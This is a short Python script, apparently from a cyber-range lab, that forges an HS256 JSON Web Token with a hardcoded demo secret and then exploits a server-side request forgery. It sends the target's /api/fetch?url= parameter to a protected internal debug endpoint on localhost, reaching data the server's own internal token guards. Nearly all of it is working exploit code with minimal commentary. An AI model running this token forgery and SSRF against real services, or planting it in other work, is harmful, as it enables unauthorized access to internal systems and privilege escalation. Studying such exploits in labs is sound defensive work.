import base64, json, hmac, hashlib, time, urllib.parse, urllib.request

SECRET = b"range-demo-secret-do-not-reuse"
def b64u(b): return base64.urlsafe_b64encode(b).rstrip(b"=").decode()
def make(payload):
    h = b64u(json.dumps({"alg":"HS256","typ":"JWT"},separators=(",",":")).encode())
    p = b64u(json.dumps(payload,separators=(",",":")).encode())
    sig = b64u(hmac.new(SECRET, f"{h}.{p}".encode(), hashlib.sha256).digest())
    return f"{h}.{p}.{sig}"

payload = {"sub":"alice","role":"user","tenant":"t1","exp":int(time.time())+3600}
tok = make(payload)
print("TOKEN:", tok)

# SSRF: fetch internal debug (server attaches X-Internal-Token)
def get(url, token):
    req = urllib.request.Request(url, headers={"Authorization":"Bearer "+token})
    try:
        with urllib.request.urlopen(req, timeout=10) as r:
            return r.status, r.read().decode("utf-8","replace")
    except Exception as e:
        return "ERR", str(e)

# 1) direct internal debug (should 403 without token)
print("=== direct /api/internal/debug (no internal token) ===")
print(get("http://127.0.0.1:8890/api/internal/debug", tok))

# 2) SSRF via /api/fetch -> internal debug
target = "http://127.0.0.1:8890/api/internal/debug"
furl = "http://127.0.0.1:8890/api/fetch?url=" + urllib.parse.quote(target, safe="")
print("=== SSRF /api/fetch?url=internal/debug ===")
print(get(furl, tok))
